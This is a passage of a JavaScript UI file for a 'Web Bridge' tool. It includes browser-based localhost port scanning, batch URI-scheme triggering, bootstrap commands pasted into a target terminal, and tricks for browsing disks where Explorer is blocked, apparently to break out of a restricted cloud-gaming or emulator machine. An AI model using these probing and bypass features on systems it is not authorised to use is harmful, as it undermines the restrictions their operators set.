        <label><input type="checkbox" id="wbm-proto-ccopy" ${protoComposeCopy ? "checked" : ""} /> 复制到剪贴板</label>
        <label><input type="checkbox" id="wbm-proto-copen" ${protoComposeOpen ? "checked" : ""} /> 组装后立即触发（用上方触发方式）</label>
      </div>
      <div style="margin-top:10px">
        <button type="button" class="wbm-btn primary" id="wbm-proto-compose" ${protoBusy ? "disabled" : ""}>🧷 组装 / 执行</button>
      </div>
    </div>

    <div class="wbm-card">
      <div class="wbm-card-head">
        <h3>📜 输出</h3>
        <div style="display:flex;gap:6px;flex-wrap:wrap">
          <button type="button" class="wbm-btn xs" id="wbm-proto-copy-out">📋 复制输出</button>
        </div>
      </div>
      <pre class="wbm-pre" id="wbm-proto-log" style="max-height:340px">${esc(protoLog || "(尚未运行。点击上方按钮，全程不依赖后端。)")}</pre>
    </div>
  `;
}

function bindProtocolEvents() {
  const uriEl = rootEl.querySelector("#wbm-proto-uri");
  if (uriEl) uriEl.addEventListener("input", () => { protoUri = uriEl.value; });
  const methodEl = rootEl.querySelector("#wbm-proto-method");
  if (methodEl) methodEl.addEventListener("change", () => { protoMethod = methodEl.value; });
  const waitEl = rootEl.querySelector("#wbm-proto-wait");
  if (waitEl) waitEl.addEventListener("input", () => { protoWaitMs = Number(waitEl.value) || 1800; });
  const schemesEl = rootEl.querySelector("#wbm-proto-schemes");
  if (schemesEl) schemesEl.addEventListener("input", () => { protoSchemesText = schemesEl.value; });
  const intervalEl = rootEl.querySelector("#wbm-proto-interval");
  if (intervalEl) intervalEl.addEventListener("input", () => { protoIntervalMs = Number(intervalEl.value) || 700; });
  const csEl = rootEl.querySelector("#wbm-proto-cscheme");
  if (csEl) csEl.addEventListener("input", () => { protoComposeScheme = csEl.value; });
  const cpEl = rootEl.querySelector("#wbm-proto-cpayload");
  if (cpEl) cpEl.addEventListener("input", () => { protoComposePayload = cpEl.value; });
  const encEl = rootEl.querySelector("#wbm-proto-cencode");
  if (encEl) encEl.addEventListener("change", () => { protoComposeEncode = encEl.checked; });
  const copyEl = rootEl.querySelector("#wbm-proto-ccopy");
  if (copyEl) copyEl.addEventListener("change", () => { protoComposeCopy = copyEl.checked; });
  const openEl = rootEl.querySelector("#wbm-proto-copen");
  if (openEl) openEl.addEventListener("change", () => { protoComposeOpen = openEl.checked; });

  rootEl.querySelectorAll("[data-proto-preset]").forEach((btn) => {
    btn.onclick = () => {
      const key = btn.getAttribute("data-proto-preset");
      const list = getPresetSchemes(key);
      protoSchemesText = list.join("\n");
      protoBatch = { list: [], idx: 0, results: [], armed: false, header: "" };
      toast(`已载入 ${list.length} 条协议`);
      render();
    };
  });

  rootEl.querySelectorAll("[data-proto-chip]").forEach((btn) => {
    btn.onclick = () => runSingleMatrixTrigger(btn.getAttribute("data-proto-chip"));
  });

  const fireBtn = rootEl.querySelector("#wbm-proto-fire");
  if (fireBtn) fireBtn.onclick = () => runProtocolTrigger();
  const autoBtn = rootEl.querySelector("#wbm-proto-auto");
  if (autoBtn) autoBtn.onclick = () => runAutoProtocolBatch();
  const autoStopBtn = rootEl.querySelector("#wbm-proto-auto-stop");
  if (autoStopBtn) autoStopBtn.onclick = () => stopAutoProtocolBatch();
  const batchBtn = rootEl.querySelector("#wbm-proto-batch");
  if (batchBtn) batchBtn.onclick = () => startProtocolBatch();
  const batchStepBtn = rootEl.querySelector("#wbm-proto-batch-step");
  if (batchStepBtn) batchStepBtn.onclick = () => stepProtocolBatch();
  const batchSkipBtn = rootEl.querySelector("#wbm-proto-batch-skip");
  if (batchSkipBtn) batchSkipBtn.onclick = () => skipProtocolBatch();
  const batchEndBtn = rootEl.querySelector("#wbm-proto-batch-end");
  if (batchEndBtn) batchEndBtn.onclick = () => endProtocolBatch();
  const batchResetBtn = rootEl.querySelector("#wbm-proto-batch-reset");
  if (batchResetBtn) batchResetBtn.onclick = () => { protoBatch.armed = false; protoBatch.idx = 0; protoBatch.results = []; protoBatch.list = []; startProtocolBatch(); };
  const composeBtn = rootEl.querySelector("#wbm-proto-compose");
  if (composeBtn) composeBtn.onclick = () => runProtocolCompose();
  const envBtn = rootEl.querySelector("#wbm-proto-env");
  if (envBtn) envBtn.onclick = () => runProtocolEnvReport();
  const clipBtn = rootEl.querySelector("#wbm-proto-clip");
  if (clipBtn) clipBtn.onclick = () => runProtocolClipboard();
  const dlBtn = rootEl.querySelector("#wbm-proto-download");
  if (dlBtn) dlBtn.onclick = () => runProtocolDownload();
  const clearBtn = rootEl.querySelector("#wbm-proto-clear");
  if (clearBtn) clearBtn.onclick = () => { protoLog = ""; protoLastVerdict = ""; protoMatrixResults = {}; protoBatch = { list: [], idx: 0, results: [], armed: false, header: "" }; render(); };
  const copyOutBtn = rootEl.querySelector("#wbm-proto-copy-out");
  if (copyOutBtn) {
    copyOutBtn.onclick = async () => {
      const ok = await copySafe(protoLog || "");
      toast(ok ? "✅ 已复制输出" : "复制失败");
    };
  }
  if (!window.__wbProtoKeyBound) {
    window.__wbProtoKeyBound = true;
    window.addEventListener("keydown", (e) => {
      if (isMiniInactive() || activeTab !== "protocol") return;
      if (!protoBatch.armed || protoAutoRunning || protoBusy) return;
      const t = e.target;
      if (t && (t.tagName === "INPUT" || t.tagName === "TEXTAREA" || t.tagName === "SELECT" || t.isContentEditable)) return;
      if (e.key === " " || e.key === "Enter") {
        e.preventDefault();
        stepProtocolBatch();
      } else if (e.key === "s" || e.key === "S") {
        e.preventDefault();
        skipProtocolBatch();
      }
    });
  }
}

// ── Render Views ────────────────────────────────────────────────────────────
function renderReconTab() {
  const openCount = portResults.filter((x) => x.status === "open").length;
  return `
    <div class="wbm-grid2">
      <div class="wbm-card">
        <div class="wbm-card-head">
          <h3>🖥️ 纯浏览器宿主与环境侦测</h3>
          <span class="wbm-pill gray">${esc(recon.osLabel)}</span>
        </div>
        <div class="wbm-kv">
          <div class="k">操作系统</div><div class="v">${esc(recon.osLabel)}</div>
          <div class="k">浏览器内核</div><div class="v">${esc(recon.browser)}</div>
          <div class="k">逻辑 CPU / 内存</div><div class="v">${esc(recon.cores)} 核 · ${esc(recon.memoryGb)}</div>
          <div class="k">GPU 渲染器</div><div class="v">${esc(recon.gpu.renderer)}</div>
          <div class="k">分辨率 / 视口</div><div class="v">${esc(recon.screen)} / ${esc(recon.viewport)}</div>
          <div class="k">时区 / 语言</div><div class="v">${esc(recon.tz)} · ${esc(recon.lang)}</div>
          <div class="k">当前源 / 存储</div><div class="v">${esc(recon.origin)} · ${esc(storageQuotaText)}</div>
        </div>
        <div class="wbm-caps">
          ${recon.caps
            .map(
              (c) => `<span class="wbm-pill ${c.ok ? "ok" : "warn"}" title="${esc(c.tip)}">${c.ok ? "✅" : "⚠️"} ${esc(c.name)}</span>`
            )
            .join("")}
        </div>
      </div>

      <div class="wbm-card">
        <div class="wbm-card-head">
          <h3>🌐 国内镜像 & 连通性实时测速</h3>
          <button type="button" class="wbm-btn primary xs" id="wbm-btn-mirrors" ${probingMirrors ? "disabled" : ""}>
            ${probingMirrors ? "⏳ 测速中..." : "⚡ 重新测速"}
          </button>
        </div>
        <div style="font-size:12px;color:var(--m-sub);margin-bottom:8px">
          自动选出当前网络最快的国内镜像，并直接填入「🚀 跨平台引导」的一键命令中。
        </div>
        <div style="display:flex;flex-direction:column;gap:5px">
          ${
            mirrorResults.length === 0
              ? `<div style="font-size:12px;color:var(--m-muted)">正在测速...</div>`
              : mirrorResults
                  .map(
                    (m, idx) => `
                  <div style="display:flex;align-items:center;justify-content:space-between;gap:8px;padding:6px 9px;border-radius:7px;background:${
                    m.ok && idx === 0 ? "#f0fdf4" : "#f8fafc"
                  };border:1px solid ${m.ok && idx === 0 ? "#86efac" : "var(--m-border)"};font-size:12px">
                    <span><strong>${m.ok ? "🟢" : "🔴"} ${esc(m.name)}</strong> ${m.ok && m.basePrefix && fastestMirrorBase === m.basePrefix ? `<span class="wbm-pill ok">已自动优选</span>` : ""}</span>
                    <span style="font-family:var(--m-mono);color:${m.ok ? "#047857" : "#b91c1c"}">${m.ok ? `${m.ms}ms (${esc(m.version)})` : esc(m.err)}</span>
                  </div>
                `
                  )
                  .join("")
          }
        </div>
      </div>
    </div>

    <div class="wbm-card">
      <div class="wbm-card-head">
        <div>
          <h3>📡 纯浏览器本地端口探测器（${portResults.length ? `发现 ${openCount} 个响应端口` : "就绪"}）</h3>
          <div style="font-size:12px;color:var(--m-muted);margin-top:2px">
            使用合法 <code>fetch</code> + 耗时/指纹探测本机 HTTP 服务；注意浏览器按 WHATWG 规范强制禁止网页探测 <code>:22 / :25 / :445</code> 等系统保留端口。
          </div>
        </div>
        <div style="display:flex;gap:6px;flex-wrap:wrap;align-items:center">
          <input type="text" id="wbm-scan-host" class="wbm-input" style="width:128px;height:28px" value="${esc(scanHost)}" placeholder="127.0.0.1" />
          <input type="text" id="wbm-scan-custom" class="wbm-input" style="width:155px;height:28px" value="${esc(customPortsText)}" placeholder="追加端口 如 22,9000" />
          <button type="button" class="wbm-btn primary xs" id="wbm-btn-scan" ${scanningPorts ? "disabled" : ""}>
            ${scanningPorts ? "⏳ 扫描中..." : "🔍 开始扫描"}
          </button>
        </div>
      </div>
      <div class="wbm-port-grid">
        ${
          portResults.length === 0
            ? `<div style="grid-column:1/-1;font-size:12px;color:var(--m-muted);padding:10px;background:#f8fafc;border:1px dashed var(--m-border-strong);border-radius:8px">点击右上角「🔍 开始扫描」按需探测本机常见端口（进页默认不主动扫 14 个端口，减少沙箱环境噪音）。</div>`
            : portResults
          .map(
            (r) => `
          <div class="wbm-port-tile ${esc(r.status)}">
            <div style="display:flex;align-items:center;justify-content:space-between;gap:4px">
              <strong style="font-family:var(--m-mono);font-size:12.5px">:${r.port} · ${esc(r.label)}</strong>
              <span class="wbm-pill ${r.status === "open" ? "ok" : r.status === "blocked" ? "warn" : "gray"}">
                ${r.status === "open" ? `${r.ms}ms` : r.status === "blocked" ? "禁访" : "关闭"}
              </span>
            </div>
            <div style="font-size:11.5px;color:var(--m-sub)">${esc(r.detail)}</div>
            ${
              r.status === "open" && (r.wbType === "webos" || r.wbType === "keeper")
                ? `<button type="button" class="wbm-btn green xs" data-upgrade-url="${esc(r.url)}">🚀 升级完整 WebOS</button>`
                : r.status === "open" && r.url
                ? `<a class="wbm-btn xs" href="${esc(r.url)}" target="_blank" rel="noopener">↗ 打开 ${esc(r.url)}</a>`
                : ""
            }
          </div>
        `
          )
          .join("")
        }
      </div>
    </div>
  `;
}

function renderBootstrapTab() {
  const cmds = buildStage1Commands();
  const activeCmd = cmds[bootOsTab] || cmds["win-ps"];
  return `
    <div class="wbm-card">
      <div class="wbm-card-head">
        <div>
          <h3>🚀 跨平台 Stage 1 极简点火命令（通用 · 免 59997）</h3>
          <div style="font-size:12px;color:var(--m-sub);margin-top:2px">
            当前页面处于极轻 Stage 0 Mini（仅加载 1 个文件）。在目标机器终端粘贴下方任意一条命令启动后端，本页将自动检测并无缝热升级为完整 WebOS！
          </div>
        </div>
        <div style="display:flex;gap:6px;align-items:center">
          <label style="font-size:12px;color:var(--m-sub)">端口:
            <input type="number" id="wbm-boot-port" class="wbm-input" style="width:82px;height:26px;display:inline-block" value="${bootPort}" />
          </label>
        </div>
      </div>

      <div style="display:flex;gap:6px;flex-wrap:wrap;margin-bottom:10px">
        <button type="button" class="wbm-btn xs ${bootOsTab === "win-ps" ? "primary" : ""}" data-os-tab="win-ps">🪟 Windows PowerShell (推荐)</button>
        <button type="button" class="wbm-btn xs ${bootOsTab === "win-py" ? "primary" : ""}" data-os-tab="win-py">🐍 Windows Python 单行</button>
        <button type="button" class="wbm-btn xs ${bootOsTab === "unix" ? "primary" : ""}" data-os-tab="unix">🐧 Linux / macOS Bash</button>
      </div>

      <pre class="wbm-pre" id="wbm-cmd-pre">${esc(activeCmd)}</pre>

      <div style="display:flex;gap:8px;flex-wrap:wrap;margin-top:10px;align-items:center">
        <button type="button" class="wbm-btn green" id="wbm-copy-watch">📋 复制命令并自动等待后端上线接管</button>
        <button type="button" class="wbm-btn" id="wbm-copy-only">📄 仅复制命令</button>
        ${
          watchTimer
            ? `<span class="wbm-pill ok">📡 监听中（第 <span id="wbm-watch-cnt">${watchAttempts}</span> 次探测 :18998 / :${bootPort}）</span>
               <button type="button" class="wbm-btn xs" id="wbm-stop-watch">停止监听</button>`
            : ""
        }
      </div>
    </div>

    <div class="wbm-grid2">
      <div class="wbm-card">
        <div class="wbm-card-head">
          <h3>🔐 密文保险箱按需预解锁（选填）</h3>
          <span class="wbm-pill ${vaultStatus.unlocked ? "ok" : "gray"}">${vaultStatus.unlocked ? "已解锁" : "未加载模块"}</span>
        </div>
        <div style="font-size:12px;color:var(--m-sub);margin-bottom:8px">
          为了保持 Stage 0 极轻，加密库默认不下载；点击解锁时才按需加载 <code>vault.js</code>，解锁后升级到完整 WebOS 自动带入 Tailscale Key 与 SSH 公钥。
        </div>
        <div style="display:flex;gap:6px">
          <input type="password" id="wbm-vault-pass" class="wbm-input" style="height:30px" placeholder="输入主口令解锁 config/vault.enc.json ..." />
          <button type="button" class="wbm-btn primary" id="wbm-vault-unlock">🔓 解锁</button>
        </div>
        ${vaultStatus.summary ? `<div style="margin-top:8px;font-size:12px;color:#047857">${esc(vaultStatus.summary)}</div>` : ""}
        ${vaultStatus.error ? `<div style="margin-top:8px;font-size:12px;color:#dc2626">${esc(vaultStatus.error)}</div>` : ""}
      </div>

      <div class="wbm-card">
        <div class="wbm-card-head">
          <h3>📱 同源直达 / MuMu / Tailscale 远程接入</h3>
        </div>
        <div style="font-size:12px;color:var(--m-sub);margin-bottom:8px">
          若目标云机或本机已跑起 <code>:18999</code>，直接用 HTTP 同源地址访问可 100% 绕开 HTTPS 混合内容和跨源 iframe 拦截：
        </div>
        <div style="display:flex;gap:6px;flex-wrap:wrap">
          <a class="wbm-btn green xs" href="http://127.0.0.1:${bootPort}/" target="_blank" rel="noopener">💻 http://127.0.0.1:${bootPort}/</a>
          <a class="wbm-btn primary xs" href="http://10.0.2.2:${bootPort}/" target="_blank" rel="noopener">📱 MuMu http://10.0.2.2:${bootPort}/</a>
          <a class="wbm-btn xs" href="http://127.0.0.1:18998/" target="_blank" rel="noopener">🛡️ Keeper :18998</a>
        </div>
      </div>
    </div>
  `;
}

function renderFilesTab() {
  const hasFSA = typeof window.showDirectoryPicker === "function";
  return `
    <div class="wbm-card">
      <div class="wbm-card-head">
        <div>
          <h3>📂 纯浏览器本地文件查看 / 编辑器（免后端 · 免 Explorer）</h3>
          <div style="font-size:12px;color:var(--m-sub);margin-top:2px">
            ${
              hasFSA
                ? "当前浏览器支持 File System Access API：授权选择目录后可直接浏览、编辑并原位保存回本地磁盘。"
                : "当前浏览器不支持目录直写，已自动提供通用文件/文件夹导入、拖拽查看与修改后导出下载。"
            }
          </div>
        </div>
        <div style="display:flex;gap:6px;flex-wrap:wrap">
          ${hasFSA ? `<button type="button" class="wbm-btn primary xs" id="wbm-fs-open-dir">📂 打开本地文件夹</button>` : ""}
          ${typeof window.showOpenFilePicker === "function" ? `<button type="button" class="wbm-btn xs" id="wbm-fs-open-file">📄 打开单个文件</button>` : ""}
          <label class="wbm-btn xs" style="cursor:pointer">📥 导入文件<input type="file" id="wbm-fs-input-files" multiple style="display:none" /></label>
          <label class="wbm-btn xs" style="cursor:pointer">📁 导入目录<input type="file" id="wbm-fs-input-dir" webkitdirectory multiple style="display:none" /></label>
          <button type="button" class="wbm-btn green xs" id="wbm-fs-opfs">💾 OPFS 浏览器私有区</button>
        </div>
      </div>

      <div style="display:flex;gap:6px;flex-wrap:wrap;align-items:center;padding:8px 10px;border-radius:8px;background:#f8fafc;border:1px solid var(--m-border);margin-bottom:10px;font-size:12px">
        <span style="color:var(--m-sub);font-weight:600">🧭 Explorer 被禁时，复制粘贴到浏览器地址栏直览磁盘：</span>
        ${["file:///C:/", "file:///D:/", "file:///C:/Users/cloudgame0/Downloads", "file:///C:/Users/cloudgame0/Tools"]
          .map((p) => `<button type="button" class="wbm-btn xs" data-copy-str="${esc(p)}">📋 ${esc(p)}</button>`)
          .join("")}
      </div>

      <div class="wbm-drop" id="wbm-fs-drop">
        🖱️ 也可直接将任意本地文件拖放到此区域立即查看 / 编辑（纯浏览器本地处理，不上传任何服务器）
      </div>

      ${
        fsEntries.length > 0 || opfsMode
          ? `
        <div style="display:flex;align-items:center;justify-content:space-between;gap:8px;flex-wrap:wrap;margin-top:10px">
          <div style="font-size:12px;color:var(--m-sub)">
            当前来源：<strong>${esc(fsSourceLabel)}</strong>（${fsEntries.length} 项）
            ${
              fsDirStack.length > 1
                ? `<button type="button" class="wbm-btn xs" id="wbm-fs-up" style="margin-left:6px">⬆ 上一级</button>`
                : ""
            }
          </div>
          ${
            fsDirHandle
              ? `<button type="button" class="wbm-btn primary xs" id="wbm-fs-new">＋ 新建文件</button>`
              : ""
          }
        </div>
        <div class="wbm-file-split">
          <div class="wbm-file-list">
            ${
              fsEntries.length === 0
                ? `<div style="padding:16px;text-align:center;color:var(--m-muted);font-size:12px">空目录 — 可点右上角「＋ 新建文件」</div>`
                : fsEntries
                    .map(
                      (e, idx) => `
                  <div class="wbm-file-row ${fsSelected && fsSelected.name === e.name ? "active" : ""}" data-fs-idx="${idx}">
                    <span style="overflow:hidden;text-overflow:ellipsis;white-space:nowrap">${e.kind === "dir" ? "📁" : "📄"} ${esc(e.name)}</span>
                    <span style="font-family:var(--m-mono);font-size:11px;color:var(--m-muted);flex-shrink:0">${e.kind === "dir" ? "" : fmtBytes(e.size)}</span>
                  </div>
                `
                    )
                    .join("")
            }
          </div>
          <div style="border:1px solid var(--m-border);border-radius:8px;padding:10px;background:#fff;display:flex;flex-direction:column;gap:8px">
            ${
              !fsSelected
                ? `<div style="margin:auto;color:var(--m-muted);font-size:12.5px;padding:40px 10px">← 点击左侧任意文件进行预览或编辑</div>`
                : `
                <div style="display:flex;align-items:center;justify-content:space-between;gap:6px;flex-wrap:wrap">
                  <strong style="font-family:var(--m-mono);font-size:12.5px">${esc(fsSelected.name)} <span style="font-weight:400;color:var(--m-muted)">(${fmtBytes(fsSelected.size)})</span></strong>
                  <div style="display:flex;gap:5px">
                    ${!fsSelected.isBinary ? `<button type="button" class="wbm-btn green xs" id="wbm-fs-save">${fsSelected.writable ? "💾 原位保存回磁盘" : "⬇️ 下载保存"}</button>` : ""}
                    ${!fsSelected.isBinary ? `<button type="button" class="wbm-btn xs" id="wbm-fs-copy-content">📋 复制全文</button>` : ""}
                  </div>
                </div>
                ${
                  fsSelected.isImage
                    ? `<img src="${esc(fsSelected.objectUrl)}" style="max-width:100%;max-height:320px;object-fit:contain;border-radius:6px;background:#f8fafc" />`
                    : fsSelected.isBinary
                    ? `<pre class="wbm-pre" style="max-height:300px">${esc(fsSelected.content)}</pre>`
                    : `<textarea id="wbm-file-editor" class="wbm-textarea" style="min-height:290px">${esc(fsSelected.content)}</textarea>`
                }
              `
            }
          </div>
        </div>
      `
          : ""
      }
    </div>
  `;
}

function renderToolsTab() {
  return `
    <div class="wbm-card">
      <div class="wbm-card-head">
        <h3>🧰 纯浏览器离线工具箱（零网络 · 零后端）</h3>
        <div style="display:flex;gap:5px;flex-wrap:wrap">
          <button type="button" class="wbm-btn xs ${toolMode === "b64enc" ? "primary" : ""}" data-tool="b64enc">Base64 编码</button>
          <button type="button" class="wbm-btn xs ${toolMode === "b64dec" ? "primary" : ""}" data-tool="b64dec">Base64 解码</button>
          <button type="button" class="wbm-btn xs ${toolMode === "urlenc" ? "primary" : ""}" data-tool="urlenc">URL 编码</button>
          <button type="button" class="wbm-btn xs ${toolMode === "urldec" ? "primary" : ""}" data-tool="urldec">URL 解码</button>
          <button type="button" class="wbm-btn xs ${toolMode === "jsonfmt" ? "primary" : ""}" data-tool="jsonfmt">JSON 美化</button>
          <button type="button" class="wbm-btn xs ${toolMode === "jsonmin" ? "primary" : ""}" data-tool="jsonmin">JSON 压缩</button>
          <button type="button" class="wbm-btn xs ${toolMode === "sha256" ? "primary" : ""}" data-tool="sha256">SHA-256</button>
          <button type="button" class="wbm-btn green xs" data-tool="keygen">🎲 生成随机密钥/UUID</button>
          <button type="button" class="wbm-btn xs" id="wbm-tool-read-clip">📋 读取剪贴板</button>
        </div>
      </div>
      <div class="wbm-grid2">
        <div>
          <div style="font-size:12px;color:var(--m-sub);margin-bottom:4px">输入文本</div>
          <textarea id="wbm-tool-in" class="wbm-textarea" placeholder="在此输入要编码、解码、格式化或计算哈希的内容...">${esc(toolInput)}</textarea>
        </div>
        <div>
          <div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:4px">
            <span style="font-size:12px;color:var(--m-sub)">输出结果</span>
            <button type="button" class="wbm-btn xs" id="wbm-tool-copy">📋 复制结果</button>
          </div>
          <textarea id="wbm-tool-out" class="wbm-textarea" readonly placeholder="转换结果将显示在这里...">${esc(toolOutput)}</textarea>
        </div>
      </div>
    </div>
  `;
}

function render() {
  if (!rootEl || isMiniInactive()) return;
  rootEl.innerHTML = `
    <div class="wbm-shell">
      <header class="wbm-header">
        <div class="wbm-brand">
          <div class="wbm-logo">WB</div>
          <strong>Web Bridge · Stage 0 Mini</strong>
          <span class="wbm-pill dark">纯浏览器零后端 · ${esc(recon.osLabel)}</span>
          <span class="wbm-pill dark" style="color:#cbd5e1">${esc(runtime.shortSha || "MINI")}</span>
        </div>
        <div class="wbm-conn-bar">
          <input type="text" id="wbm-remote-url" class="wbm-conn-input" value="${esc(remoteInput)}" placeholder="100.x:18999 或 127.0.0.1:18999" spellcheck="false" />
          <button type="button" class="wbm-btn green" id="wbm-btn-connect">🔌 连接并升级完整版</button>
          <button type="button" class="wbm-btn dark" id="wbm-btn-force-full" title="即使当前无本地后端，也手动加载完整 WebOS 界面">↗ 展开完整版</button>
        </div>
      </header>

      <nav class="wbm-tabs">
        <button type="button" class="wbm-tab ${activeTab === "recon" ? "active" : ""}" data-tab="recon">📡 环境侦测 & 端口扫描</button>
        <button type="button" class="wbm-tab ${activeTab === "bootstrap" ? "active" : ""}" data-tab="bootstrap">🚀 跨平台 Mini 引导</button>
        <button type="button" class="wbm-tab ${activeTab === "files" ? "active" : ""}" data-tab="files">📂 纯浏览器本地文件</button>
        <button type="button" class="wbm-tab ${activeTab === "tools" ? "active" : ""}" data-tab="tools">🧰 离线工具箱</button>
        <button type="button" class="wbm-tab ${activeTab === "protocol" ? "active" : ""}" data-tab="protocol">🧪 协议触发实验室</button>
      </nav>

      <main class="wbm-main">
        ${
          rocketPhase === "igniting_59997" || rocketPhase === "watching_keeper" || rocketPhase === "upgrading"
            ? `<div class="wbm-card" style="border-color:#60a5fa;background:linear-gradient(180deg,#ffffff 0%,#f0f9ff 100%)">
                 <div class="wbm-card-head" style="margin-bottom:6px">
                   <div style="display:flex;align-items:center;gap:8px;flex-wrap:wrap">
                     <strong>🚀 Stage 0 → Stage 1 (:18998) → Stage 2 (:${bootPort}) 多级推进中</strong>
                     <span class="wbm-pill ok">第 <span id="wbm-watch-cnt">${watchAttempts}</span> 次轮询</span>
                   </div>
                   <div style="display:flex;gap:6px;flex-wrap:wrap">
                     <button type="button" class="wbm-btn primary xs" id="wbm-retry-keeper-upgrade">🔄 重试部署 :${bootPort}</button>
                     <a class="wbm-btn xs" href="http://${esc(recon.isMuMu ? "10.0.2.2" : "127.0.0.1")}:18998/" target="_blank" rel="noopener">🛡️ :18998 救援台</a>
                     <button type="button" class="wbm-btn xs" id="wbm-copy-rocket-log">📋 复制日志</button>
                     ${watchTimer ? `<button type="button" class="wbm-btn xs" id="wbm-stop-rocket">⏹ 停止推进</button>` : ""}
                   </div>
                 </div>
                 <div id="wbm-rocket-detail" style="font-size:12.5px;color:#1e40af;margin-bottom:8px">${esc(rocketDetail)}</div>
                 <pre class="wbm-pre" id="wbm-rocket-log" style="max-height:200px">${esc(rocketLogText || "(等待 Stage 1 守护输出实时日志...)")}</pre>
               </div>`
            : discoveredBackend && discoveredBackend.type === "webos"
            ? `<div class="wbm-banner green">
                 <span>🎉 <strong>已发现可用后端：</strong><code>${esc(discoveredBackend.url)}</code>（${esc(discoveredBackend.detail)}）</span>
                 <button type="button" class="wbm-btn green xs" id="wbm-banner-upgrade">🚀 立即热升级为完整 WebOS</button>
               </div>`
            : discoveredBackend && discoveredBackend.type === "taskmanager"
            ? `<div class="wbm-banner green">
                 <span>🟢 <strong>${esc(rocketDetail)}</strong></span>
                 <div style="display:flex;gap:6px;flex-wrap:wrap">
                   <button type="button" class="wbm-btn primary xs" id="wbm-banner-ignite-59997">🚀 经 59997 两段点火 (:18998 → :${bootPort})</button>
                   <button type="button" class="wbm-btn xs" id="wbm-banner-reprobe">🔄 重新探测</button>
                 </div>
               </div>`
            : `<div class="wbm-banner">
                 <span>⚡ <strong>Stage 0 状态：</strong>${esc(rocketDetail)}</span>
                 <div style="display:flex;gap:6px;flex-wrap:wrap">
                   <button type="button" class="wbm-btn xs" id="wbm-banner-reprobe">🔄 重新探测本地端口</button>
                   <button type="button" class="wbm-btn primary xs" id="wbm-banner-goto-boot">🚀 部署 Stage 1 后端</button>
                 </div>
               </div>`
        }

        ${
          activeTab === "recon"
            ? renderReconTab()
            : activeTab === "bootstrap"
            ? renderBootstrapTab()
            : activeTab === "files"
            ? renderFilesTab()
            : activeTab === "protocol"
            ? renderProtocolTab()
            : renderToolsTab()
        }
      </main>
    </div>
  `;

  bindEvents();
}

function bindEvents() {
  const remoteEl = rootEl.querySelector("#wbm-remote-url");
  if (remoteEl) {
    remoteEl.addEventListener("input", () => { remoteInput = remoteEl.value; });
    remoteEl.addEventListener("keydown", (e) => { if (e.key === "Enter") connectAndUpgrade(remoteEl.value); });
  }
  const connBtn = rootEl.querySelector("#wbm-btn-connect");
  if (connBtn) connBtn.onclick = () => connectAndUpgrade(remoteEl ? remoteEl.value : remoteInput);

  const forceFullBtn = rootEl.querySelector("#wbm-btn-force-full");
  if (forceFullBtn) {
    forceFullBtn.onclick = () => {
      requestUpgradeToFull({});
    };
  }

  rootEl.querySelectorAll("[data-tab]").forEach((btn) => {
    btn.onclick = () => {
      activeTab = btn.getAttribute("data-tab");
      render();
    };
  });

  const bannerUp = rootEl.querySelector("#wbm-banner-upgrade");
  if (bannerUp && discoveredBackend) {
    bannerUp.onclick = () => connectAndUpgrade(discoveredBackend.url);
  }
  const bannerIgnTm = rootEl.querySelector("#wbm-banner-ignite-59997");
  if (bannerIgnTm && discoveredBackend) {
    bannerIgnTm.onclick = () => {
      let h = "127.0.0.1";
      try { h = new URL(discoveredBackend.url).hostname || "127.0.0.1"; } catch (_) {}
      trigger59997Stage1Ignition(h);
    };
  }
  const bannerReprobe = rootEl.querySelector("#wbm-banner-reprobe");
  if (bannerReprobe) {
    bannerReprobe.onclick = () => {
      runtime.explicitMini = false;
      runStage0DiscoverySequence();
    };
  }
  const retryKeeperBtn = rootEl.querySelector("#wbm-retry-keeper-upgrade");
  if (retryKeeperBtn) {
    retryKeeperBtn.onclick = async () => {
      const host = recon.isMuMu ? "10.0.2.2" : "127.0.0.1";
      rocketDetail = `🔄 正在请求 Stage 1 守护 (${host}:18998) 重新拉取最新引导器部署 :${bootPort}...`;
      rocketLogText = `[Stage 0] 手动触发 POST http://${host}:18998/api/keeper/upgrade ...\n`;
      keeperKickSent = true;
      render();
      try {
        const r = await fetch(`http://${host}:18998/api/keeper/upgrade`, {
          method: "POST",
          mode: "cors",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify({ async: true })
        });
        const j = await r.json().catch(() => ({}));
        if (r.ok && j.ok !== false) {
          toast("🚀 已触发 Keeper 重新拉取最新引导器部署", 3000);
          if (!watchTimer) startWatch(host);
        } else {
          toast("⚠️ 触发失败: " + (j.error || `HTTP ${r.status}`), 4000);
        }
      } catch (e) {
        toast("⚠️ 无法连接 :18998 Keeper: " + (e.message || e), 4000);
      }
    };
  }
  const copyRLog = rootEl.querySelector("#wbm-copy-rocket-log");
  if (copyRLog) {
    copyRLog.onclick = async () => {
      const ok = await copySafe(rocketLogText || "");
      toast(ok ? "✅ 已复制 Stage 1 推进日志" : "复制失败");
    };
  }
  const stopRBtn = rootEl.querySelector("#wbm-stop-rocket");
  if (stopRBtn) stopRBtn.onclick = () => stopWatch();

  const bannerBoot = rootEl.querySelector("#wbm-banner-goto-boot");
  if (bannerBoot) {
    bannerBoot.onclick = () => {
      activeTab = "bootstrap";
      render();
    };
  }

  // Recon tab events
  const mirrorBtn = rootEl.querySelector("#wbm-btn-mirrors");
  if (mirrorBtn) mirrorBtn.onclick = () => runMirrorProbe();
  const hostInput = rootEl.querySelector("#wbm-scan-host");
  if (hostInput) hostInput.addEventListener("input", () => { scanHost = hostInput.value; });
  const customInput = rootEl.querySelector("#wbm-scan-custom");
  if (customInput) customInput.addEventListener("input", () => { customPortsText = customInput.value; });
  const scanBtn = rootEl.querySelector("#wbm-btn-scan");
  if (scanBtn) scanBtn.onclick = () => runPortScan();

  rootEl.querySelectorAll("[data-upgrade-url]").forEach((btn) => {
    btn.onclick = () => connectAndUpgrade(btn.getAttribute("data-upgrade-url"));
  });

  // Bootstrap tab events
  const bpInput = rootEl.querySelector("#wbm-boot-port");
  if (bpInput) {
    bpInput.addEventListener("change", () => {
      bootPort = Math.max(1024, Math.min(65535, Number(bpInput.value) || 18999));
      render();
    });
  }
  rootEl.querySelectorAll("[data-os-tab]").forEach((btn) => {
    btn.onclick = () => {
      bootOsTab = btn.getAttribute("data-os-tab");
      render();
    };
  });
  const copyWatchBtn = rootEl.querySelector("#wbm-copy-watch");
  if (copyWatchBtn) {
    copyWatchBtn.onclick = async () => {
      const cmd = buildStage1Commands()[bootOsTab] || "";
      const ok = await copySafe(cmd);
